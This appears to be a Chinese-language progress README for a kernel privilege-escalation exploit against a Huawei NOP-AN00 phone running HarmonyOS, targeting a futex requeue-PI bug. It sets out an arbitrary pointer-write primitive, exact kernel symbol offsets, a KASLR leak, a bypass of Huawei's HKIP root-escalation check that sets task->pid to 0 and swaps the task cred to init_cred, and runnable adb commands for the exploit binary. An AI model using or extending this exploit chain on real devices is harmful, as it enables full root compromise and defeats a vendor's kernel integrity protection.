# CVE-2026-43499 (GhostLock) — HUAWEI NOP-AN00 进展报告

目标设备：`NOP-AN00`（Kirin 9000 / `hisilicon,baltimore` / DT `kirin9000`），HarmonyOS 3.0.0，
内核 `Linux 5.10.43 #1 SMP PREEMPT`（`uname -r = 5.10.43`，`39-bit VAs`，SELinux enforcing）。

约束（用户给定，不可放宽）：不解 BL 锁、不用工程机、无第二台设备、只有 uid 2000 的 `shell` 域。
本仓库只保存**可复现的代码、脚本、配置与结论文档**；厂商全量包 / 解包镜像 / 内核源码 tar /
NDK / 外部 clone 都在 `.gitignore` 里。

> 本 README 聚焦 **CVE-2026-43499**。同仓库的 CVE-2026-98260（`release_task()` 里的
> `rb_erase`）作为备用写原语另见 `work/timer-98260/`，本文不展开。

---

## 1. 一句话现状

> 已经拿到**确定性触发 + 任意目标 8 字节“指针写” + `.data` 落点可算 + 用户态读回**；
> 缺口只剩两处：**写入落地还不够稳**（本轮 1/4），以及**华为 HKIP critdata 会在改动
> cred/临界数据后把设备打死**。

## 2. 能力阶梯（每条都有真机或反汇编证据）

| 级别 | 能力 | 状态 | 证据 |
|---|---|---|---|
| L1 | KASLR slide | ⚠️ 有（`perf` 采样），大 slide 下偏 0x1480000 | §59.5、`_work/pstore_r59.txt` |
| L2 | 触发器：`CMP_REQUEUE_PI → EDEADLK` 回滚留悬空 `pi_blocked_on` | ✅ 确定性（`errno=35`） | 各轮日志 |
| L2' | 伪 `rt_mutex_waiter` 盖章（pselect `fd_set`） | ✅ 稳定 | `stamp: pc=… right=… left=…` |
| L2'' | **任意目标 8 字节写**（值 = 任选“可写地址”） | ✅ 真机 | §15.11、§21.2；本轮 §59.2 |
| L2b | 写 kernel `.data`（`ashmem_misc.fops`、`pid_max`、`boot_id` …） | ✅ 落点可算 | §59.2：`boot_id` 读回 |
| L2c | **用户态读回** | ✅ 新 | `/proc/sys/kernel/random/boot_id` |
| L2d | 通用 kread（借 sysctl `data` 指针） | ⬜ 已通设计，未实施 | §59.7 P1 |
| L3 | `task->cred = <我方页>` 生效 | ✅ 生效 | 崩溃点出现在 `__arm64_sys_getuid` / `selinux_file_permission` |
| L4 | 页归属（让泄漏块变成我们 send 的那一页） | ❌ 卡住 | §37–§39（SLUB `min_partial`） |
| L5 | uid 0 且进程存活 | ⚠️ **绕过机制已定**（`task->pid = 0`），实现就绪，受落地率阻塞 | §60.3–§60.6；本轮 17 次写未落地（§60.7） |
| L6 | KernelSU 模块加载 / handoff | ❌ 未开始 | — |

## 3. 漏洞本体的写原语（代数已定死）

`CMP_REQUEUE_PI` 的 `EDEADLK` 回滚让 `task->pi_blocked_on` 悬空；随后 `rt_mutex_dequeue()`
把**我们伪造的节点**交给 `rb_erase_cached()`。走 `!child` 臂（`rb_right = 0`，`rb_left = T`）：

```c
/* rbtree_augmented.h:223 —— "Still case 1, but this time the child is node->rb_left" */
tmp->__rb_parent_color = pc = node->__rb_parent_color;   /* *(u64*)T = pc          */
parent = __rb_parent(pc);                                /* pc & ~3               */
__rb_change_child(node, tmp, parent, root);              /* *(parent+8|+0x10) = T */
rebalance = NULL;
```

⇒ **两笔 8 字节写**：

1. `*T = pc` —— `T` 任意（只要可写）；`pc` 是我们盖章进去的值 ⇒ **写入值可任选**，
   但必须是一个“可写地址”（因为第二笔要写 `pc+8` 或 `pc+0x10`）；
2. `*(pc+8)` 或 `*(pc+0x10) = T` —— 落在 `pc` 附近，需要那一页可写。

因此这个原语是**指针写**，不能写 0、不能写常数（§10.2、§15.11）。
第二笔的落点（`+8` 还是 `+0x10`）取决于 `*(pc+8) == node`，实测两笔都可能出现（§59.2 B 组）。

## 4. 地址学

### 4.1 段表（kallsyms，相对 `_text`）

| 区间 | 偏移 | 属性 |
|---|---|---|
| `.text` | `0x1000 – 0x2820000` | RO+X |
| `data_ro_after_init` | `0x2820000 – 0x2830000` | RO（`mark_rodata_ro`） |
| `rodata`（含 NOTES/PGD） | `0x2830000 – 0x3310000` | RO（`mark_constdata_ro`，到 `__init_begin`） |
| **`.data`** | **`0x36d3000 – 0x3d26808`** | **RW** |
| `.bss` | `0x3d26808 – 0x438c8d0` | RW |

常用锚点：`pid_max 0x3704648`、`init_cred 0x37048d0`、`ashmem_misc.fops 0x3b97708`、
`sysctl_bootid 0x3eeac44`、`empty_zero_page 0x3d27000`。

### 4.2 镜像 ↔ 线性映射：delta = **0x80000**（本轮实测，取代旧的 delta = 0）

```
alias(image_off) = PAGE_OFFSET + 0x80000 + image_off        (PAGE_OFFSET = 0xffffff8000000000)
```

对照实验（同配方，只改地址）：

| 目标 | 结果 |
|---|---|
| `ffffff8003704648`（delta=0 的 `pid_max`） | 存活，`pid_max` 仍 32768 ⇒ **没写中** |
| `ffffff8003f6ac44`（delta=0x80000 的 `sysctl_bootid`） | **写中**：`boot_id` 前 8 字节变成我们写入的指针 |

```
before  boot_id = 541be17b-64cd-48a6-8226-20c8687fd877
after   boot_id = 34acf603-80ff-ffff-8226-20c8687fd877     ← 0xffffff8003f6ac34 的小端字节
```

profile 已改：`kernel_phys_load = 0x80080000`、`kernel_phys_offset = 0x80000000`
（旧值两者相同 ⇒ delta 0 ⇒ 所有 `.data` 目标低 512 KiB，这正是历史上
“别名到不了 `.data`”“write to read-only memory”的真因）。

### 4.3 KASLR slide 的坑

`perf_kaslr_slide_probe()` 只接受 **2 MiB 对齐**候选（`kAlign = 0x200000`），而本机真实
slide 是 64 KiB 粒度（`0x1946880000 & 0x1fffff = 0x80000`），所以**永远取不到精确值**；
实机一次 image 模式写入的 oops 反解出 true `_text = 0xffffffd956880000`，而 probe 给了
`0xffffffd955400000`（偏 `0x1480000`），于是写进了 `.text` → 只读 fault。
修法见 §59.5（`kAlign=0x10000` + 区间一致性 + getpid 路径 allow-list），当前不阻塞主线。

## 5. 观测面（本轮新增，很重要）

| 通道 | 状态 | 说明 |
|---|---|---|
| `/proc/sys/kernel/random/boot_id` | ✅ 可读可改 | 16 字节；把 `sysctl_bootid` 写成我们挑的地址后，读它就能看到写入值 ⇒ **读回通道** |
| `/proc/sys/kernel/pid_max` | ⚠️ 可写但**别碰** | 读回没错，但写 >32768 会引爆 HKIP（§6） |
| `/sys/fs/pstore/console-ramoops-0` | ✅ 世界可读 | 崩溃现场（oops/寄存器/调用栈）唯一来源 |
| `perf_event_paranoid = -1` | ✅ 开放 | 取 slide 的唯一非崩溃通道 |
| `/proc/self/pagemap` | ❌ PFN 全 0 | 复验仍否定 |
| `/proc/kallsyms`、`kptr_restrict`、`dmesg_restrict` | ❌ `Permission denied` | SELinux `shell` 域 |
| `/proc/cmdline`、`/proc/iomem`、DT `chosen/*` | ❌ `Permission denied` | 含 `kaslr-seed`、`initrd-start` |
| skb `recv()` 读回 payload 页 | ❌ 原理不可行 | 那一页早已释放（§21.12）；已有 `boot_id` 替代 |

## 6. 新硬约束：HKIP critdata

`platform_source/see/drivers/hhee/hkip/{critdata.c,hkip.h}`（本机开源树）：

* 每个任务有两张 **定长 `PID_MAX_DEFAULT`(32768) 位图**：`hkip_uid_root_bits` / `hkip_gid_root_bits`，
  页对齐、由安全世界 `ROWM` 保护；
* `hkip_get_bit(bits, pos, 32768)`：`pos >= 32768` 一律返回 **false**；
* `hkip_set_bit()` 在需要置位时走 `hkip_hvc4(HKIP_HVC_ROWM_SET_BIT, …)`，被拒就 **`BUG()`**
  （`critdata.c:156`）；
* `hkip_check_uid_root()`：若该任务的“基线位”是 0，而当前 creds 的
  `uid/euid/suid == 0`、或 `cap_inheritable/cap_permitted` 非空、或 `fsuid == 0`
  ⇒ `pr_alert("UID root escalation!")` + `SIGKILL`。

实机（把 `pid_max` 写大之后）：

```
[381.703704s] [pid:33419,cpu5,netd,4]UID root escalation!
[381.703826s] [pid:33419,cpu5,netd,6]kernel BUG at platform_source/see/drivers/hhee/hkip/critdata.c:156!
[381.703948s] [pid:33419,cpu5,netd,3]pc : cap_vm_enough_memory+0xfc/0x104
```

⇒ 两条结论：
1. `pid_max` 一旦被写 >32768，后续 `fork()` 拿到的 pid 超界 ⇒ 真 root 任务也被判“非 root”
   ⇒ `SIGKILL` + `BUG()` ⇒ panic。**`pid_max` 只能当“我确实写进去了”的一次性自毁证据。**
2. cred 路线必须过 HKIP：基线位在 `hkip_init_task()`（fork 时）按当时 creds 计算，
   所以**在 fork 之后把 cred 换成 uid 0 ⇒ 必然被抓**。这解释了此前 cred 替换“生效但进程静默消失”。

### 6.1 绕过：`task->pid = 0`（§60）

`hkip_get_task_bit(bits, task, def)` 在 `task_pid_nr(task) == 0` 时直接返回 `def`
（`hkip_check_uid_root`/`hkip_check_gid_root` 都传 `true`），而 `hkip_set_task_bit` 在
`pid == 0` 时连 HVC 都不发。所以：

* 用值写把 `*(task+0x640) = PAGE_OFFSET`（`0xffffff8000000000`）⇒ `pid = 0`、`tgid = 0xffffff80`，
  HKIP 的 uid 与 gid 两条检查同时失效，**不需要碰 ROWM 位图、不会 `BUG()`、也不会误清真 root 进程的位**；
* 第二笔 `*(PAGE_OFFSET+8)` 落在 `_text` 之前的镜像头填充区，不在活数据上；
* `thread_pid` 不变 ⇒ `getpid()`/信号/`wait`/`/proc` 查找照旧；
* 之后从这个任务 fork 出来的子任务在 `hkip_init_task()` 里按 `init_cred` 计算，**uid+gid 两位都会被
  HVC 合法置真** ⇒ 子进程是可 fork/exec 的真 root。

实现落在 `cve_2026_43499_backend.cpp` 的 `w2()`，由 `GLK_L5` 打开：先 pid0，再
`cred = &init_cred`（别名 `0xffffff80037848d0`），判定只看 victim 回报的 `getuid()`。

### 6.2 零写臂的修复

leaf 写（`value = 0`）的 `pc` 必须是 **RB_RED**：`rbtree_augmented.h:221` 的
`rebalance = __rb_is_black(pc) ? parent : NULL`，`pc = target-8` 是偶数 ⇒ 会走
`__rb_erase_color(target-8, …)`，而它不是 rb_node ⇒ panic（W1 在本机不可用的真因）。
改成 `(target - 8) | 1` 后 `rebalance = NULL`，只剩 `*(target) = 0`，即干净的任意地址 8 字节零写。

## 7. 本轮重新验证的“此前被否定在本机不可行”的选项

| 选项 | 旧结论 | 本轮复验 | 裁定 |
|---|---|---|---|
| 写 `.data` / `clean_alias` 到 `.data` | 不可用（§15.11/§21.3/§22.6） | delta 修正后写中 `sysctl_bootid` 并读回 | **推翻**：唯一原因是 delta |
| `pid_max` 作为观察点 | 否定（§40 无可达消费者） | 能写中，但立刻 HKIP panic | **成立但自杀**，不采用 |
| 用户态读回通道 | 「本质不可用」（§21.12） | `boot_id` 直接读回写入值 | skb 那条仍死，**已有替代** |
| 镜像地址写 `.data`（`GLK_TARGET_IMAGE`） | 曾判“目标只读” | 实为 slide 偏 0x1480000 打进 `.text` | **不是只读问题** |
| delta = 0（profile 前提） | 曾当作已验证 | 直接证伪 | **已改 profile** |
| `/proc/self/pagemap` 取 PFN | 否定 | 复测全 0 | 仍否定 |
| `kallsyms`/`cmdline`/`iomem`/DT/`kptr`/`dmesg` | 否定 | 全部 `Permission denied` | 仍否定 |
| `perf_event_paranoid` | 开放 | 仍 `-1` | 仍开放 |
| sigreturn/fpsimd 盖章（Mate60 路线） | 本机不成立 | 不需要，pselect 已稳定 | 不再需要 |
| 「写 0」 | 否定（§10.2） | 未复投 | 仍否定 |
| `X8` 64 字节 oops 转储 | 不可靠 | 本轮 oops 正常打印 `X0:` | 只能调试用 |

## 8. 卡点与下一步（按代价排序）

1. **P0 写入落地（当前唯一硬卡点）**：`GLK_ORDERED=1` 时链确实跑到伪 waiter，但死在
   `rt_mutex_adjust_prio_chain+0x1f8` 的 `ldar w8,[x25]`（`x25 = waiter->lock`，值是**已释放栈帧残留的
   用户态指针**）⇒ **盖章漏掉了 waiter 的 `0x38`**；不带 ORDERED 则链根本不走到 `rt_mutex_dequeue()`。
   §61 给了反汇编与三组 `fd_set` 的窗口错位分析。下一步：`GLK_VERIFY_PAGE` 探出实际覆盖面，
   再做“第二组补盖章”（`GLK_TWO_PASS` 的第二遍不应固定 `shift=8`）。**注意：`MemFree < ~250 MB`
   会让进程在 post-spray settle 里被 OOM 杀掉，看起来像“没落地”，实验前先冷启。**
2. **P1 把 `boot_id` 升级成 kread**：`kernel.hostname` 的 `ctl_table.data` 在 `.data`，
   把它改成任意可写地址后 `cat /proc/sys/kernel/hostname` 会打印该地址起 ≤64 字节
   ⇒ 通用读（顺带白拿 slide：读任一 `proc_handler` 就是 text 指针）。
   代价：写入值只能是“可写地址”，且第二笔会改写目标 `+0x10`。
3. **P2 L5 链验证**：落地恢复后按 §60.8 的顺序验（victim 报 uid 0 → 存活 → fork 出的 worker
   报 uid 0 → handoff）。
4. **P3 修 `perf_kaslr_slide_probe()`**（§59.5），恢复 image 模式，作为 delta 之外的第二条路。
5. **P4 页归属（L4）**：让泄漏块成为我们 send 的那一页（SLUB `min_partial`），
   成功后才能真正控制 `pc` 指向的页内容。

## 9. 复现

```sh
# profile（v2 wire），delta 已改为 0x80000
python _work/py/gen_bin.py work/ghostlock-profile/profileN.bin -2 1
adb push work/ghostlock-profile/profileN.bin /data/local/tmp/profile.bin && adb shell sync

# native（NDK 静态；产物 build/native/ghostlock）
python _work/py/build_ghostlock_native.py

# 真机：别名模式写 sysctl_bootid，并用 boot_id 读回
adb shell 'cd /data/local/tmp; env \
  GLK_TARGET_OFF=3eeac44 GLK_PARENT_RAW=ffffff8003f6ac34 \
  GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
  GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
  GLK_DRIVE=1 GLK_ARM_CHILD=1 \
  timeout 120 ./glkUQ --load-prebuilt-profile ./profile.bin'
adb shell 'cat /proc/sys/kernel/random/boot_id'     # 应变成写入值的小端字节

# 一键单次实验（T/V 由参数给定，打印 pid_max / boot_id）
adb shell 'cd /data/local/tmp; sh alias_one.sh <T> <V> tag'

# 崩溃现场
adb shell 'cat /sys/fs/pstore/console-ramoops-0'
```

运行前确认 `free -m` 可用内存足够（历史经验 ≥ ~1 GB），否则 native 会静默 `rc=0`。
设备上可能还留着 `glkU4`…`glkUQ` 多个二进制，以 `glkUQ` 为准。

## 10. 目录

| 路径 | 内容 |
|---|---|
| `work/cve-2026-43499-revisit.md` | **主日志**（§1–§59），每轮结论、实验、oops 摘录 |
| `work/ghostlock-profile/` | 机型 profile：`5.10.43.conf`（HOCON）、`profileN.bin`（GLK1 v2）、生成器说明 |
| `work/nop-an00-exploit/` | 从 CyberMeowfia 参考实现移植的独立工程（`REPORT_nop-an00.md`） |
| `work/cve-value-assessment-nop-an00-v2.md` | 价值评估（§6 的“43499 只能写指针”结论已被 §41/§59 改写，待更新） |
| `work/timer-98260/` | 备用写原语（CVE-2026-98260）与 `payload_model.py` |
| `_work/py/` | kallsyms 解析、反汇编、偏移校验、profile/bin 生成、各阶段 patch 与文档生成脚本 |
| `_work/dev/` | 设备侧探针与实验脚本（`alias_one.sh`、`pidmax_read.sh`、`perfips.c`、`logsink.so` …） |
| `_work/pstore_*.txt` | 关键崩溃现场的 pstore 全文（`r59` = 只读 fault，`hkip` = critdata BUG） |
| `ghostlock-app/` | 上游 GhostLock-App 工作副本（独立 git，未纳入本仓库） |

## 11. 文档索引（按时间倒序）

* `work/cve-2026-43499-revisit.md` §59 — 本文档对应的一轮：delta=0x80000、`boot_id` 读回、HKIP
* §41 — 更正“整幅镜像只读”：`mark_rodata_ro`/`mark_constdata_ro` 不覆盖 `.data`
* §37–§40 — SLUB `min_partial`、分片几何 order-3、两条“免泄漏拿可控页”旁路关闭
* §29 — 本机上限的第一次系统性收口
* §21–§22 — 确定性 8 字节写成立、slide 投票、cred 指针替换生效
* §10–§17 — 写原语的代数推导与第一批真机实验
